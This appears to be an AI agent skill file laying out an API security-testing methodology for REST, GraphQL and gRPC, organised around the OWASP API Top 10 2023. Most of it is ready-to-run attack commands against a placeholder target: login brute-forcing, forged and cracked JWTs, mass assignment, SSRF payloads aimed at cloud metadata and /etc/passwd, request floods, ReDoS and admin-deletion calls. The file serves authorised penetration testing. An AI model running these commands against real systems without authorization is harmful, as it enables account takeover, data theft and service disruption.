---
name: api-testing-methodology
description: >
  API security testing methodology, OWASP API Security Top 10 2023 (BOLA,
  broken auth, BOPLA, unrestricted consumption, BFLA, sensitive business
  flows, SSRF, misconfig, improper inventory, unsafe consumption),
  REST/GraphQL/gRPC testing approaches. Use when performing API security
  testing or following OWASP API Top 10.
---

# API Testing Methodology

## Purpose

Provide a structured methodology for API security testing covering REST,
GraphQL, and gRPC APIs. This skill maps testing activities to the OWASP
API Security Top 10 (2023 edition) and provides practical tool usage,
attack payloads, and detection techniques for each vulnerability category.

## Prerequisites

- API documentation (Swagger/OpenAPI, GraphQL schema, or protobuf definitions)
- Multiple test accounts with different privilege levels
- Burp Suite Professional with extensions (Autorize, InQL, Param Miner)
- Postman or Insomnia for API exploration
- Command-line tools: curl, httpie, jq, grpcurl
- Fuzzing tools: ffuf, wfuzz, nuclei
- Written authorization for testing

## Core Workflow

### Phase 1 -- API Discovery and Documentation

Identify all API endpoints and understand the API surface.

```bash
# Discover API endpoints from documentation
# Check common documentation paths
curl -s https://target.com/swagger.json | jq .
curl -s https://target.com/api-docs
curl -s https://target.com/openapi.json | jq .
curl -s https://target.com/v1/api-docs
curl -s https://target.com/.well-known/openapi.json

# Discover endpoints from JavaScript files
cat js-files.txt | while read url; do
    curl -s "$url" | grep -oP '"/api/[^"]*"' | sort -u
done

# Discover GraphQL endpoints
curl -s -X POST https://target.com/graphql \
     -H "Content-Type: application/json" \
     -d '{"query":"{ __schema { types { name } } }"}'

# Brute-force API paths
ffuf -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt \
     -u https://target.com/api/FUZZ -mc 200,201,401,403

# Discover API versions
for v in v1 v2 v3 v4; do
    curl -s -o /dev/null -w "%{http_code} $v\n" "https://target.com/api/$v/users"
done

# gRPC reflection
grpcurl -plaintext target.com:50051 list
grpcurl -plaintext target.com:50051 describe
```

### Phase 2 -- OWASP API Security Top 10 (2023) Testing

#### API1:2023 -- Broken Object Level Authorization (BOLA/IDOR)

```bash
# Test with two different user accounts
# User A's token accessing User B's resources

# Sequential ID testing
curl -H "Authorization: Bearer TOKEN_A" https://target.com/api/users/1001
curl -H "Authorization: Bearer TOKEN_A" https://target.com/api/users/1002

# UUID testing (enumerate from other endpoints)
curl -H "Authorization: Bearer TOKEN_A" \
     https://target.com/api/orders/UUID_BELONGING_TO_USER_B

# Burp Suite Autorize extension:
# 1. Configure low-privilege token in Autorize
# 2. Browse as high-privilege user
# 3. Autorize automatically replays requests with low-priv token
# 4. Compare responses to identify BOLA

# Test BOLA in nested resources
curl -H "Authorization: Bearer TOKEN_A" \
     https://target.com/api/users/1002/documents
curl -H "Authorization: Bearer TOKEN_A" \
     https://target.com/api/organizations/2/settings
```

#### API2:2023 -- Broken Authentication

```bash
# Test authentication weaknesses
# Brute-force login
ffuf -w /usr/share/seclists/Passwords/Common-Credentials/top-1000.txt \
     -u https://target.com/api/auth/login \
     -X POST -H "Content-Type: application/json" \
     -d '{"username":"admin","password":"FUZZ"}' \
     -mc 200

# JWT testing
# Decode JWT
echo "JWT_TOKEN" | cut -d. -f2 | base64 -d | jq .

# Test none algorithm
python3 -c "
import jwt
token = jwt.encode({'sub':'admin','role':'admin'}, '', algorithm='none')
print(token)
"

# Test weak signing key
hashcat -m 16500 jwt_hash.txt /usr/share/wordlists/rockyou.txt

# Test token expiration
# Use expired tokens and check if they are still accepted

# Test password reset flow
curl -X POST https://target.com/api/auth/reset-password \
     -d '{"email":"victim@target.com"}' -v
```

#### API3:2023 -- Broken Object Property Level Authorization (BOPLA)

```bash
# Mass assignment: add unexpected fields
curl -X PUT https://target.com/api/users/me \
     -H "Authorization: Bearer TOKEN" \
     -H "Content-Type: application/json" \
     -d '{"name":"Test","role":"admin","isAdmin":true,"balance":99999}'

# Excessive data exposure: check response for extra fields
curl -H "Authorization: Bearer TOKEN" \
     https://target.com/api/users/me | jq .
# Look for: internal IDs, email, phone, SSN, hashed passwords,
# internal flags, creation metadata
```

#### API4:2023 -- Unrestricted Resource Consumption

```bash
# Test rate limiting
for i in $(seq 1 200); do
    curl -s -o /dev/null -w "%{http_code}\n" \
         -X POST https://target.com/api/auth/login \
         -d '{"username":"test","password":"test'$i'"}' &
done
wait

# Test pagination abuse
curl "https://target.com/api/users?page=1&per_page=999999"
curl "https://target.com/api/users?limit=-1"

# Test file upload size limits
dd if=/dev/zero bs=1M count=500 of=large_file.bin
curl -X POST https://target.com/api/upload \
     -F "file=@large_file.bin" -v

# Test regex DoS (ReDoS)
curl "https://target.com/api/search?q=$(python3 -c 'print("a"*50000+"!")')"

# Test GraphQL query depth
curl -X POST https://target.com/graphql \
     -H "Content-Type: application/json" \
     -d '{"query":"{ users { friends { friends { friends { friends { name } } } } } }"}'
```

#### API5:2023 -- Broken Function Level Authorization (BFLA)

```bash
# Access admin endpoints with regular user token
curl -H "Authorization: Bearer REGULAR_USER_TOKEN" \
     https://target.com/api/admin/users
curl -H "Authorization: Bearer REGULAR_USER_TOKEN" \
     -X DELETE https://target.com/api/admin/users/1001

# Test HTTP method switching
curl -X GET https://target.com/api/users     # Allowed
curl -X PUT https://target.com/api/users/1   # Should be blocked?
curl -X DELETE https://target.com/api/users/1 # Should be blocked?

# Test path traversal to admin functions
curl -H "Authorization: Bearer TOKEN" https://target.com/api/v1/admin/config
curl -H "Authorization: Bearer TOKEN" https://target.com/api/internal/metrics
```

#### API6:2023 -- Unrestricted Access to Sensitive Business Flows

```bash
# Automate business flows that should have anti-automation controls
# Purchase flow abuse
for i in $(seq 1 100); do
    curl -X POST https://target.com/api/purchase \
         -H "Authorization: Bearer TOKEN" \
         -d '{"item_id":"limited_item","quantity":1}' &
done

# Coupon/referral abuse
# Test if codes can be reused or generated predictably

# Account creation abuse
# Create many accounts rapidly to test anti-bot controls
```

#### API7:2023 -- Server-Side Request Forgery (SSRF)

```bash
# Test URL parameters for SSRF
curl -X POST https://target.com/api/fetch-url \
     -d '{"url":"http://169.254.169.254/latest/meta-data/"}'
curl -X POST https://target.com/api/webhook \
     -d '{"callback_url":"http://internal-server:8080/admin"}'

# Test with DNS rebinding and alternative protocols
# file:///etc/passwd
# dict://internal:6379/INFO
# gopher://internal:25/
```

#### API8:2023 -- Security Misconfiguration

```bash
# Check CORS configuration
curl -H "Origin: https://evil.com" -I https://target.com/api/users
# Look for: Access-Control-Allow-Origin: * or reflected origin

# Check security headers
curl -sI https://target.com/api/ | grep -iE "x-frame|content-security|strict-transport"

# Check verbose error messages
curl https://target.com/api/users/invalid-id
curl -X POST https://target.com/api/users -d '{invalid json}'

# Check for debug endpoints
curl https://target.com/api/debug
curl https://target.com/api/health
curl https://target.com/api/metrics
curl https://target.com/api/env
```

#### API9:2023 -- Improper Inventory Management

```bash
# Discover old API versions
for v in v0 v1 v2 v3 beta staging internal; do
    curl -s -o /dev/null -w "%{http_code} $v\n" \
         "https://target.com/api/$v/users"
done

# Check for shadow APIs on different hosts
curl https://api.target.com/users
curl https://api-dev.target.com/users
curl https://api-staging.target.com/users
curl https://mobile-api.target.com/users

# Test deprecated endpoints
# Old versions may lack security controls added to newer versions
```

#### API10:2023 -- Unsafe Consumption of APIs

```bash
# Test how the API handles data from third-party APIs
# Inject payloads in webhook data that the API consumes
# Test callback URLs for SSRF and injection
# Test import features that consume external data
```

### Phase 3 -- GraphQL-Specific Testing

```bash
# Introspection query
curl -X POST https://target.com/graphql \
     -H "Content-Type: application/json" \
     -d '{"query":"{ __schema { queryType { name } mutationType { name } types { name kind fields { name type { name kind } } } } }"}'

# Use InQL Burp extension or graphql-voyager for visualization

# Test for query batching
curl -X POST https://target.com/graphql \
     -H "Content-Type: application/json" \
     -d '[{"query":"{ user(id:1) { name } }"},{"query":"{ user(id:2) { name } }"}]'

# Test for query depth limits and cost analysis
# Deeply nested queries can cause DoS
```

### Phase 4 -- gRPC-Specific Testing

```bash
# Service discovery via reflection
grpcurl -plaintext target.com:50051 list
grpcurl -plaintext target.com:50051 describe .ServiceName

# Call methods
grpcurl -plaintext -d '{"id": 1}' target.com:50051 users.UserService/GetUser

# Fuzz gRPC parameters
grpcurl -plaintext -d '{"id": -1}' target.com:50051 users.UserService/GetUser
grpcurl -plaintext -d '{"id": 999999999}' target.com:50051 users.UserService/GetUser
```

## Quick Reference

| OWASP API Top 10       | Test Approach                    | Key Tool              |
|------------------------|----------------------------------|-----------------------|
| API1 BOLA              | Access other users' resources    | Burp Autorize         |
| API2 Broken Auth       | JWT attacks, brute-force         | jwt_tool, hashcat     |
| API3 BOPLA             | Mass assignment, data leakage    | Burp Suite, curl      |
| API4 Resource Consume  | Rate limit, pagination abuse     | Turbo Intruder, curl  |
| API5 BFLA              | Access admin functions            | Burp Autorize         |
| API6 Business Flows    | Automation abuse                 | Custom scripts        |
| API7 SSRF              | URL parameter injection          | Burp Collaborator     |
| API8 Misconfiguration  | CORS, headers, debug endpoints   | curl, nuclei          |
| API9 Inventory         | Version enumeration, shadow APIs | ffuf, curl            |
| API10 Unsafe Consume   | Third-party data injection       | Burp Suite            |

| API Type | Discovery Tool          | Testing Tool           | Doc Format    |
|----------|-------------------------|------------------------|---------------|
| REST     | ffuf, Swagger UI        | Burp Suite, Postman    | OpenAPI/Swagger|
| GraphQL  | InQL, graphql-voyager   | Burp + InQL, Altair    | SDL/Introspect|
| gRPC     | grpcurl, grpc-web-devtools| grpcurl, ghz          | Protobuf      |
| SOAP     | SoapUI                  | SoapUI, Burp           | WSDL          |

## Constraints

- Always test with multiple privilege levels (unauthenticated, user, admin)
- Never modify or delete production data during testing
- Rate limiting tests should be conducted carefully to avoid service disruption
- GraphQL introspection may be disabled; use alternative discovery methods
- gRPC requires specific tooling; HTTP-based tools may not work directly
- Document all API versions discovered, even if not fully tested
- Test both documented and undocumented endpoints
- API keys in URLs should be flagged as findings regardless of other issues
